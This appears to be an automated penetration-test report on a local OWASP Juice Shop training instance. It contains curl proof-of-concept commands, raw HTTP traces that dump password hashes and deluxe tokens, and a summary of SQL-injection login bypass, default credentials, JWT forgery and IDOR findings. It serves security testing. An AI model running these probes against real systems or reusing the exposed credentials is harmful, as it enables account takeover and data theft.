Impact: unauthenticated disclosure of confidential business information plus a map of sensitive server-side files that assists further exploitation.

**PoC:**

```
curl -s http://juice:3000/robots.txt
# User-agent: *
# Disallow: /ftp

curl -s http://juice:3000/ftp/ | grep -oE 'href="[^"]+"'
# href="acquisitions.md" href="announcement_encrypted.md" href="coupons_2013.md.bak"
# href="encrypt.pyc" href="incident-support.kdbx" href="package.json.bak" href="package-lock.json.bak" href="suspicious_errors.yml" href="quarantine"

curl -s http://juice:3000/ftp/acquisitions.md
# # Planned Acquisitions
# > This document is confidential! Do not distribute!
# Our company plans to acquire several competitors within the next year.
# This will have a significant stock market impact ...
```

**Explicitly bound evidence (declared order):**
- Binding #59: proof, traffic #17254
GET /ftp/ returns serve-index listing of all FTP files

```text
{
  "id": 17254,
  "url": "http://juice:3000/ftp/",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/ftp/",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "<!DOCTYPE html>\n<html>\n  <head>\n    <meta charset='utf-8'> \n    <meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no\" />\n    <title>listing directory /ftp/</title>\n    <style>* {\n  margin: 0;\n  padding: 0;\n  outline: 0;\n}\n\nbody {\n  padding: 80px 100px;\n  font: 13px \"Helvetica Neue\", \"Lucida Grande\", \"Arial\";\n  background: #ECE9E9 -webkit-gradient(linear, 0% 0%, 0% 100%, from(#fff), to(#ECE9E9));\n  background: #ECE9E9 -moz-linear-gradient(top, #fff, #ECE9E9);\n  background-repeat: no-repeat;\n  color: #555;\n  -webkit-font-smoothing: antialiased;\n}\nh1, h2, h3 {\n  font-size: 22px;\n  color: #343434;\n}\nh1 em, h2 em {\n  padding: 0 5px;\n  font-weight: normal;\n}\nh1 {\n  font-size: 60px;\n}\nh2 {\n  margin-top: 10px;\n}\nh3 {\n  margin: 5px 0 10px 0;\n  padding-bottom: 5px;\n  border-bottom: 1px solid #eee;\n  font-size: 18px;\n}\nul li {\n  list-style: none;\n}\nul li:hover {\n  cursor: pointer;\n  color: #2e2e2e;\n}\nul li .path {\n  padding-left: 5px;\n  font-weight: bold;\n}\nul li .line {\n  padding-right: 5px;\n  font-style: italic;\n}\nul li:first-child .path {\n  padding-left: 0;\n}\np {\n  line-height: 1.5;\n}\na {\n  color: #555;\n  text-decoration: none;\n}\na:hover {\n  color: #303030;\n}\n#stacktrace {\n  margin-top: 15px;\n}\n.directory h1 {\n  margin-bottom: 15px;\n  font-size: 18px;\n}\nul#files {\n  width: 100%;\n  height: 100%;\n  overflow: hidden;\n}\nul#files li {\n  float: left;\n  width: 30%;\n  line-height: 25px;\n  margin: 1px;\n}\nul#files li a {\n  display: block;\n  height: 25px;\n  border: 1px solid transparent;\n  -webkit-border-radius: 5px;\n  -moz-border-radius: 5px;\n  border-radius: 5px;\n  overflow: hidden;\n  white-space: nowrap;\n}\nul#files li a:focus,\nul#files li a:hover {\n  background: rgba(255,255,255,0.65);\n  border: 1px solid #ececec;\n}\nul#files li a.highlight {\n  -webkit-transition: background .4s ease-in-out;\n  background: #ffff4f;\n  border-color: #E9DC51;\n}\n#search {\n  display: block;\n  position: fixed;\n  top: 20px;\n  right: 20px;\n  width: 90px;\n  -webkit-transition: width ease 0.2s, opacity ease 0.4s;\n  -moz-transition: width ease 0.2s, opacity ease 0.4s;\n  -webkit-border-radius: 32px;\n  -moz-border-radius: 32px;\n  -webkit-box-shadow: inset 0px 0px 3px rgba(0, 0, 0, 0.25), inset 0px 1px 3px rgba(0, 0, 0, 0.7), 0px 1px 0px rgba(255, 255, 255, 0.03);\n  -moz-box-shadow: inset 0px 0px 3px rgba(0, 0, 0, 0.25), inset 0px 1px 3px rgba(0, 0, 0, 0.7), 0px 1px 0px rgba(255, 255, 255, 0.03);\n  -webkit-font-smoothing: antialiased;\n  text-align: left;\n  font: 13px \"Helvetica Neue\", Arial, sans-serif;\n  padding: 4px 10px;\n  border: none;\n  background: transparent;\n  margin-bottom: 0;\n  outline: none;\n  opacity: 0.7;\n  color: #888;\n}\n#search:focus {\n  width: 120px;\n  opacity: 1.0; \n}\n\n/*views*/\n#files span {\n  display: inline-block;\n  overflow: hidden;\n  text-overflow: ellipsis;\n  text-indent: 10px;\n}\n#files .name {\n  background-repeat: no-repeat;\n}\n#files .icon .name {\n  text-indent: 28px;\n}\n\n/*tiles*/\n.view-tiles .name {\n  width: 100%;\n  background-position: 8px 5px;\n}\n.view-tiles .size,\n.view-tiles .date {\n  display: none;\n}\n\n/*details*/\nul#files.view-details li {\n  float: none;\n  display: block;\n  width: 90%;\n}\nul#files.view-details li.header {\n  height: 25px;\n  background: #000;\n  color: #fff;\n  font-weight: bold;\n}\n.view-details .header {\n  border-radius: 5px;\n}\n.view-details .name {\n  width: 60%;\n  background-position: 8px 5px;\n}\n.view-details .size {\n  width: 10%;\n}\n.view-details .date {\n  width: 30%;\n}\n.view-details .size,\n.view-details .date {\n  text-align: right;\n  direction: rtl;\n}\n\n/*mobile*/\n@media (max-width: 768px) {\n  body {\n    font-size: 13px;\n    line-height: 16px;\n    padding: 0;\n  }\n  #search {\n    position: static;\n    width: 100%;\n    font-size: 2em;\n    line-height: 1.8em;\n    text-indent: 10px;\n    border: 0;\n    border-radius: 0;\n    padding: 10px 0;\n    margin: 0;\n  }\n  #search:focus {\n    width: 100%;\n    border: 0;\n    opacity: 1;\n  }\n  .directory h1 {\n    font-size: 2em;\n    line-height: 1.5em;\n    color: #fff;\n    background: #000;\n    padding: 15px 10px;\n    margin: 0;\n  }\n  ul#files {\n    border-top: 1px solid #cacaca;\n  }\n  ul#files li {\n    float: none;\n    width: auto !important;\n    display: block;\n    border-bottom: 1px solid #cacaca;\n    font-size: 2em;\n    line-height: 1.2em;\n    text-indent: 0;\n    margin: 0;\n  }\n  ul#files li:nth-child(odd) {\n    background: #e0e0e0;\n  }\n  ul#files li a {\n    height: auto;\n    border: 0;\n    border-radius: 0;\n    padding: 15px 10px;\n  }\n  ul#files li a:focus,\n  ul#files li a:hover {\n    border: 0;\n  }\n  #files .header,\n  #files .size,\n  #files .date {\n    display: none !important;\n  }\n  #files .name {\n    float: none;\n    display: inline-block;\n    width: 100%;\n    text-indent: 0;\n    background-position: 0 50%;\n  }\n  #files .icon .name {\n    text-indent: 41px;\n  }\n}\n#files .icon-directory .name {\n  background-image: url(data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAMAAAAoLQ9TAAAABGdBTUEAALGPC/xhBQAAAWtQTFRFAAAA/PPQ9Nhc2q402qQ12qs2/PTX2pg12p81+/LM89NE9dto2q82+/fp2rM22qY39d6U+/bo2qo2/frx/vz32q812qs12qE279SU8c4w9NZP+/LK//367s9y7s925cp0/vzw9t92//342po2/vz25s1579B6+OSO2bQ0/v799NyT8tE79dld8Msm+OrC/vzx79KA2IYs7s6I9d6R4cJe9+OF/PLI/fry79OF/v30//328tWB89RJ8c9p8c0u9eCf//7+9txs6sts5Mdr+++5+u2z/vrv+/fq6cFz8dBs8tA57
[excerpt truncated; full stored snapshot is in JSON export]
```

- Binding #60: proof, traffic #17279
GET /ftp/acquisitions.md 200 returning the confidential planned-acquisitions document

```text
{
  "id": 17279,
  "url": "http://juice:3000/ftp/acquisitions.md",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/ftp/acquisitions.md",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "# Planned Acquisitions\n\n> This document is confidential! Do not distribute!\n\nOur company plans to acquire several competitors within the next year.\nThis will have a significant stock market impact as we will elaborate in\ndetail in the following paragraph:\n\nLorem ipsum dolor sit amet, consetetur sadipscing elitr, sed diam nonumy\neirmod tempor invidunt ut labore et dolore magna aliquyam erat, sed diam\nvoluptua. At vero eos et accusam et justo duo dolores et ea rebum. Stet\nclita kasd gubergren, no sea takimata sanctus est Lorem ipsum dolor sit\namet. Lorem ipsum dolor sit amet, consetetur sadipscing elitr, sed diam\nnonumy eirmod tempor invidunt ut labore et dolore magna aliquyam erat,\nsed diam voluptua. At vero eos et accusam et justo duo dolores et ea\nrebum. Stet clita kasd gubergren, no sea takimata sanctus est Lorem\nipsum dolor sit amet.\n\nOur shareholders will be excited. It's true. No fake news.\n",
    "status": 200,
    "headers": {
      "Date": "Mon, 09 Nov 2026 02:30:08 GMT",
      "ETag": "W/\"38d-1a13097c458\"",
      "Vary": "Accept-Encoding",
      "Connection": "keep-alive",
      "Keep-Alive": "timeout=5",
      "Content-Type": "text/markdown; charset=UTF-8",
      "X-Recruiting": "/#/jobs",
      "Accept-Ranges": "bytes",
      "Cache-Control": "public, max-age=0",
      "Last-Modified": "Mon, 12 Oct 2026 14:50:15 GMT",
      "Content-Length": "909",
      "Feature-Policy": "payment 'self'",
      "X-Frame-Options": "SAMEORIGIN",
      "X-Content-Type-Options": "nosniff",
      "Access-Control-Allow-Origin": "*"
    }
  },
  "created_at": "2026-11-09 02:30:08.628890+00:00"
}
```


### #673 — Unauthenticated /rest/memories exposes users' password hashes, deluxe tokens and PII

- **Severity:** high
- **State:** confirmed
- **From intent:** Enumerate and fingerprint the full attack surface of http://juice:3000 (OWASP Juice Shop 20.3.0): probe REST API paths (e.g. /api/Products, /rest/user/whoami, /api/Feedbacks, /rest/basket, /rest/admin/*), exposed static paths (/ftp/, /metrics, /robots.txt, /sitemap.xml, /.well-known), and analyze frontend JS bundles for hidden endpoints, recording discovered assets and unauthenticated behaviour as baseline facts.

GET http://juice:3000/rest/memories requires no authentication or Authorization header and returns every "memory" (social post) with its eagerly-loaded `User` association serialized in full. The response includes each user's id, username, email, MD5 `password` hash, `role`, `deluxeToken`, `lastLoginIp`, `profileImage` and `totpSecret`.

Accounts disclosed without authentication (from a single response):
- user id 4 / bkimminich / bjoern.kimminich@gmail.com / password MD5 6edd9d726cbdc873c539e41ae8757b8c / role admin
- user id 13 / bjoern@owasp.org / password MD5 9283f1b2e9669749081963be0462e466 / role deluxe / deluxeToken efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4
- user id 21 / evmrox / ethereum@juice-sh.op / password MD5 2c17c6393771ee3048ae34d6b380c5ec / role deluxe / deluxeToken b49b30b294d8c76f5a34fc243b9b9cccb057b3f675b07a5782276a547957f8ff
- user id 18 / j0hNny / john@juice-sh.op / password MD5 00479e957b6b42c459ee5746478e4d45
- user id 19 / E=ma2 / emma@juice-sh.op / password MD5 402f1c4a75e316afec5a6ea63147f739

Disclosing unsalted-but-fast MD5 hashes for an administrator plus reusable deluxe-membership tokens is a direct path to account takeover (crack the hash or simply replay the deluxeToken) and leaks PII. The frontend never calls this endpoint unauthenticated, so it is an unnecessary, over-permissive data feed (Excessive Data Exposure / Broken Access Control).

**PoC:**

```
curl -s http://juice:3000/rest/memories | head -c 600
# -> {"status":"success","data":[{"UserId":13,...,"User":{"id":13,...,"email":"bjoern@owasp.org","password":"9283f1b2e9669749081963be0462e466","role":"deluxe","deluxeToken":"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4"...
# Admin record: "email":"bjoern.kimminich@gmail.com","password":"6edd9d726cbdc873c539e41ae8757b8c","role":"admin"
```

**Explicitly bound evidence (declared order):**
- Binding #56: proof, traffic #17320
Unauthenticated GET /rest/memories 200 returning User objects with password MD5 hashes, deluxeTokens and admin role

```text
{
  "id": 17320,
  "url": "http://juice:3000/rest/memories",
  "method": "GET",
  "status": 200,
  "node_id": null,
  "request": {
    "url": "http://juice:3000/rest/memories",
    "body": "",
    "method": "GET",
    "headers": {
      "Host": "juice:3000",
      "Accept": "*/*",
      "Connection": "keep-alive",
      "User-Agent": "python-httpx/0.28.1",
      "Accept-Encoding": "gzip, deflate, br, zstd"
    }
  },
  "response": {
    "body": "{\"status\":\"success\",\"data\":[{\"UserId\":13,\"id\":1,\"caption\":\"😼 #zatschi #whoneedsfourlegs\",\"imagePath\":\"assets/public/images/uploads/ᓚᘏᗢ-#zatschi-#whoneedsfourlegs-1572600969477.jpg\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\",\"User\":{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"password\":\"9283f1b2e9669749081963be0462e466\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null}},{\"UserId\":4,\"id\":2,\"caption\":\"Magn(et)ificent!\",\"imagePath\":\"assets/public/images/uploads/magn(et)ificent!-1571814229653.jpg\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\",\"User\":{\"id\":4,\"username\":\"bkimminich\",\"email\":\"bjoern.kimminich@gmail.com\",\"password\":\"6edd9d726cbdc873c539e41ae8757b8c\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null}},{\"UserId\":4,\"id\":3,\"caption\":\"My rare collectors item! [̲̅$̲̅(̲̅ ͡° ͜ʖ ͡°̲̅)̲̅$̲̅]\",\"imagePath\":\"assets/public/images/uploads/my-rare-collectors-item!-[̲̅$̲̅(̲̅-͡°-͜ʖ-͡°̲̅)̲̅$̲̅]-1572603645543.jpg\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\",\"User\":{\"id\":4,\"username\":\"bkimminich\",\"email\":\"bjoern.kimminich@gmail.com\",\"password\":\"6edd9d726cbdc873c539e41ae8757b8c\",\"role\":\"admin\",\"deluxeToken\":\"\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/defaultAdmin.png\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.693Z\",\"updatedAt\":\"2026-11-09T02:28:50.693Z\",\"deletedAt\":null}},{\"UserId\":21,\"id\":4,\"caption\":\"Welcome to the Bee Haven (/#/bee-haven)🐝\",\"imagePath\":\"assets/public/images/uploads/BeeHaven.png\",\"createdAt\":\"2026-11-09T02:28:56.984Z\",\"updatedAt\":\"2026-11-09T02:28:56.984Z\",\"User\":{\"id\":21,\"username\":\"evmrox\",\"email\":\"ethereum@juice-sh.op\",\"password\":\"2c17c6393771ee3048ae34d6b380c5ec\",\"role\":\"deluxe\",\"deluxeToken\":\"b49b30b294d8c76f5a34fc243b9b9cccb057b3f675b07a5782276a547957f8ff\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/default.svg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null}},{\"UserId\":13,\"id\":5,\"caption\":\"Sorted the pieces, starting assembly process...\",\"imagePath\":\"assets/public/images/uploads/sorted-the-pieces,-starting-assembly-process-1721152307290.jpg\",\"createdAt\":\"2026-11-09T02:28:56.985Z\",\"updatedAt\":\"2026-11-09T02:28:56.985Z\",\"User\":{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"password\":\"9283f1b2e9669749081963be0462e466\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null}},{\"UserId\":13,\"id\":6,\"caption\":\"Building something literally bottom up...\",\"imagePath\":\"assets/public/images/uploads/building-something-literally-bottom-up-1721152342603.jpg\",\"createdAt\":\"2026-11-09T02:28:56.985Z\",\"updatedAt\":\"2026-11-09T02:28:56.985Z\",\"User\":{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"password\":\"9283f1b2e9669749081963be0462e466\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null}},{\"UserId\":13,\"id\":7,\"caption\":\"Putting in the hardware...\",\"imagePath\":\"assets/public/images/uploads/putting-in-the-hardware-1721152366854.jpg\",\"createdAt\":\"2026-11-09T02:28:56.985Z\",\"updatedAt\":\"2026-11-09T02:28:56.985Z\",\"User\":{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"password\":\"9283f1b2e9669749081963be0462e466\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026-11-09T02:28:50.694Z\",\"deletedAt\":null}},{\"UserId\":13,\"id\":8,\"caption\":\"Everything up and running!\",\"imagePath\":\"assets/public/images/uploads/everything-up-and-running!-1721152385146.jpg\",\"createdAt\":\"2026-11-09T02:28:56.985Z\",\"updatedAt\":\"2026-11-09T02:28:56.985Z\",\"User\":{\"id\":13,\"username\":\"\",\"email\":\"bjoern@owasp.org\",\"password\":\"9283f1b2e9669749081963be0462e466\",\"role\":\"deluxe\",\"deluxeToken\":\"efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4\",\"lastLoginIp\":\"\",\"profileImage\":\"assets/public/images/uploads/13.jpg\",\"totpSecret\":\"\",\"isActive\":true,\"createdAt\":\"2026-11-09T02:28:50.694Z\",\"updatedAt\":\"2026
[excerpt truncated; full stored snapshot is in JSON export]
```



## Facts

- **#696** (observed) Authentication at http://juice:3000 is defeatable four ways — SQLi auth bypass in the login email field, default admin/admin123 credentials, alg:none JWT forgery to admin, and an unauthenticated-at-role-level SecurityAnswers API that yields arbitrary account takeover — while the reset endpoint itself resisted SQL injection.
- **#682** (observed) Access-control/IDOR testing confirmed a customer account can read any basket (/rest/basket/{id}), list/modify/delete any basket item (/api/BasketItems), enumerate all user records (/api/Users, /api/Users/{id}), pull every user's auth details incl live deluxe tokens (/rest/user/authentication-details), and self-register an admin account via role mass assignment; /rest/admin/application-* is also served unauthenticated.
- **#677** (observed) Full unauthenticated attack surface of http://juice:3000 enumerated: OWASP Juice Shop 20.3.0 on Express 4.22.1 exposes /rest/memories (user password hashes), /api/Feedbacks, /rest/admin/application-configuration, /api/Challenges, /api/Hints, /metrics, an indexable /ftp/ and /.well-known/, and verbose Express stack traces revealing internal paths, while auth-protected REST endpoints correctly return 401.

## Assets

### service (1)
- `http://juice:3000|` · parent: juice

### endpoint (14)
- `http://juice:3000/ftp/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/authentication-details|get` · parent: http://juice:3000|
- `http://juice:3000/rest/memories|get` · parent: http://juice:3000|
- `http://juice:3000/metrics|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/reset-password|post` · parent: http://juice:3000|
- `http://juice:3000/rest/admin/application-configuration|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/login|post` · parent: http://juice:3000|
- `http://juice:3000/api/Challenges|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/search|get` · parent: http://juice:3000|
- `http://juice:3000/api/Feedbacks|get` · parent: http://juice:3000|
- `http://juice:3000/rest/basket/{id}|get` · parent: http://juice:3000|
- `http://juice:3000/api/BasketItems/{id}|get,put,delete` · parent: http://juice:3000|
- `http://juice:3000/api/Users|get,post` · parent: http://juice:3000|
- `http://juice:3000/api/SecurityAnswers/|get` · parent: http://juice:3000|

